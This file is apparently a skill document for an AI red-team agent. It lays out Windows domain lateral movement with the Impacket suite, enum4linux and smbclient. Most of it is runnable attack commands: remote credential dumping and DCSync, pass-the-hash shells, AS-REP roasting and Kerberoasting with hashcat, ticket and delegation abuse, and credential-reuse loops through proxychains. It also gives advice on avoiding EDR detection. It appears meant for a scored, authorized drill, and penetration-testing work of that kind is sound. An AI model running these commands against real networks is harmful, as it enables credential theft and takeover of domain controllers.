---
name: lateral-movement
description: "Intranet lateral movement and privilege escalation: the Impacket suite (PtH/PsExec/WMI/DCOM/Kerberos/credential dumping) plus enum4linux/smbclient information enumeration"
whenToUse: Already inside the intranet and you need existing credentials or hashes to move laterally to other hosts, enumerate the domain environment, dump credentials, or find a path to the domain controller
role: internal
enabled: true
---

# Intranet lateral movement and privilege escalation (Impacket suite)

Once you hold one machine and intranet reachability, **moving laterally to more hosts** (`server-host`) and **finding the domain controller / core systems** (`central-system`)
are the main line of the intranet phase. This machine has **61 `impacket-*` commands** installed (shipped with Kali), the workhorse toolset for this phase.

## Local tools

| Tool | Path | Purpose |
| --- | --- | --- |
| Impacket suite | `/usr/bin/impacket-*` (61 commands) | Protocol-level lateral movement, credential dumping, Kerberos attacks |
| enum4linux | `/usr/bin/enum4linux` | SMB/domain information enumeration (users, shares, policies) |
| smbclient | `/usr/bin/smbclient` | Share browsing and read/write |
| nbtscan | `/usr/bin/nbtscan` | NetBIOS name scanning |
| proxychains4 | `/usr/bin/proxychains4` | Reach the intranet through a tunnel (**use `-f` temporary configs only**) |

## 0. What to do first (information decides the play)

```bash
# 1) See what I have (credentials/hashes/domain information)
#    redteam_credential_list / redteam_access_list / redteam_asset_query
# 2) Enumerate the domain environment (once you have a domain account)
impacket-GetADUsers <domain>/<user>:<pass> -dc-ip <DC_IP> -all
impacket-GetADComputers <domain>/<user>:<pass> -dc-ip <DC_IP>
enum4linux -a <target>               # works without credentials: users/shares/policies

# 3) Shares and files
smbclient -L //<target> -N                                  # list shares over a null session
smbclient //<target>/<share> -U <user>%<pass>                # read a share
impacket-smbclient <domain>/<user>:<pass>@<target>           # interactive: cd/ls/get/put
```

**Intranet scanning still uses gogo/fscan** (skills `gogo-intranet` / `fscan-intranet`) - this skill covers "how to move once you are in".

## 1. Credential dumping (top priority after taking a machine)

```bash
# 1) Remote dump of SAM/LSA/SECRETS (needs admin credentials)
impacket-secretsdump <domain>/<user>:<pass>@<target>
impacket-secretsdump -hashes :<NThash> <domain>/<user>@<target>    # dump directly with a hash

# 2) Dump local SAM only
impacket-secretsdump -sam sam.hive -system system.hive LOCAL

# 3) DCSync (with domain admin/replication rights, take every hash in the domain at once) -- the key step toward the DC
impacket-secretsdump <domain>/<admin>:<pass>@<DC_IP> -just-dc

# 4) Grab cleartext/tickets: use a target-side tool (e.g. mimikatz) or lsassy
#    crack the hashes offline with credential-attack, or go straight to PtH (see below)
```

**Handling the output**: add every dumped `NTLM` hash with `redteam_credential_add` (`source=credential-dump`;
put cleartext passwords in `secret_value`, and hashes in `note` or `secret_value` with the type marked), and store the files under `runs/`.

## 2. Pass-the-Hash (PtH: lateral movement without cracking)

```bash
# Command execution
impacket-psexec  -hashes :<NThash> <domain>/<user>@<target>          # interactive SYSTEM shell (noisy)
impacket-wmiexec -hashes :<NThash> <domain>/<user>@<target>          # semi-interactive, quieter (recommended)
impacket-atexec  -hashes :<NThash> <domain>/<user>@<target> "whoami" # single command, quietest
impacket-smbexec -hashes :<NThash> <domain>/<user>@<target>          # execution through a service

# Fetch files
impacket-smbclient -hashes :<NThash> <domain>/<user>@<target>

# Databases
impacket-mssqlclient -hashes :<NThash> <domain>/<user>@<target>
```

**psexec drops a service, is noisy and may be blocked by AV**; prefer `wmiexec`/`atexec`.

## 3. Kerberos attacks (in a domain environment)

```bash
# 1) Username enumeration + AS-REP capture (no password needed; find accounts without pre-authentication)
impacket-GetNPUsers <domain>/ -usersfile runs/users.txt -dc-ip <DC_IP> -format hashcat -outputfile runs/asrep.txt
hashcat -m 18200 runs/asrep.txt /usr/share/wordlists/rockyou.txt      # offline cracking

# 2) Kerberoasting (find service accounts with an SPN, capture TGS for offline cracking)
impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <DC_IP> -request -outputfile runs/kerberoast.txt
hashcat -m 13100 runs/kerberoast.txt /usr/share/wordlists/rockyou.txt

# 3) Requesting and using tickets
impacket-getTGT <domain>/<user>:<pass> -dc-ip <DC_IP>            # request a TGT -> .ccache
export KRB5CCNAME=/path/to/user.ccache
impacket-wmiexec -k -no-pass <domain>/<user>@<target>            # lateral movement with the ticket

# 4) Delegation attacks (an in-domain privilege escalation path)
impacket-findDelegation <domain>/<user>:<pass> -dc-ip <DC_IP>
impacket-getST -spn <spn> -impersonate administrator <domain>/<user>:<pass>
```

## 4. Credential reuse (far faster than attacking; always try it first)

After obtaining any account/hash, **try it laterally first** rather than rushing to attack a new vulnerability:
1. Try the same password on other hosts (`wmiexec` in a batch) and other protocols (SMB/WinRM/RDP/SSH/MSSQL/MySQL);
2. Local admin password reuse (machines imaged from the same image often share it) - **this is the highest-hit-rate move in intranet lateral movement**;
3. Domain accounts -> try every machine in the domain, every share, and the OA/mail/jump-host/ops platform backends;
4. Hashes -> PtH against every reachable host (write a loop, driven by `runs/hosts.txt`).

## 5. Working with tunnels (when intranet targets are not directly reachable)

```bash
# Prefix every command with proxychains4 using a temporary config (do not change system configuration)
cat > runs/proxychains-1080.conf <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF

proxychains4 -f runs/proxychains-1080.conf impacket-wmiexec -hashes :<hash> <domain>/<user>@10.0.0.5
proxychains4 -f runs/proxychains-1080.conf enum4linux -a 10.0.0.6
# ⚠️ Note: proxychains only proxies TCP; the UDP part of Kerberos and some reverse-connection scenarios need chisel/frp port forwarding
```

## 6. Discipline and boundaries

1. **Converge first**: the goal of the intranet phase is **core systems** (domain controllers / jump hosts / ops platforms / database clusters / code repositories / backup systems),
   not attacking every machine. Lateral movement is only the means; the scoring points are `server-host` and `central-system`.
2. **Noise control**: `psexec` drops a service and `secretsdump` touches LSASS, both of which EDR watches;
   prefer `wmiexec`/`atexec`, control the frequency, and do not brute-force laterally across a whole segment.
3. **Do not lock yourself out**: repeated failures on a domain account trigger lockout policy; reuse existing credentials first, and follow the rate-limiting discipline in skill `credential-attack` for weak-password brute force.
4. **No destructive operations**: do not stop services, do not change system configuration, and do not delete logs (unless the drill explicitly requires it and the user agrees).
5. **Register every new host**: `redteam_asset_add` (intranet asset, `scope` becomes internal automatically),
   `redteam_access_add` on successful access, `redteam_credential_add` for credentials.

## 7. Output and persistence (mandatory)

1. **Score every host you move laterally to**: `redteam_score_hit` (`server-host`), `evidence` written as
   "source host -> target host:port | which credential/hash | execution result" (e.g. `10.0.0.5 -> 10.0.0.9:445 | PtH local admin hash | whoami=nt authority\system`).
2. **Score core systems**: reaching a domain controller/jump host/ops platform/database cluster -> `central-system`;
   massive data obtained -> `bigdata-system` (**must state the actual record count; only >=1,000,000 records counts**).
3. **Credential persistence**: `redteam_credential_add`, with `source` stated precisely (`credential-dump`/`Kerberoasting`/`AS-REP`/`credential-reuse`/`offline-crack`),
   `tool` holding the literal command, cleartext passwords in `secret_value`, and file paths in `secret_ref`.
4. **Access session persistence**: `redteam_access_add` (`method=smb`/`wmi`/`pth`/`kerberos`/`ssh`/`rdp`).
5. `redteam_chain_add` for each key action: `stage_code=internal` (privilege obtained inside the intranet) or `target` (target taken),
   **`tool` holds the literal command** (including key parameters such as `-hashes`, `-k -no-pass`, and the `proxychains4 -f ...` prefix),
   `result` holds the output summary - the report must be reproducible from it.
6. **Feed the knowledge base**: add generally useful exploit scripts that were verified to work with `redteam_poc_add` (`category` + `engagement` + `asset_target` + `verified_note`, sanitized).
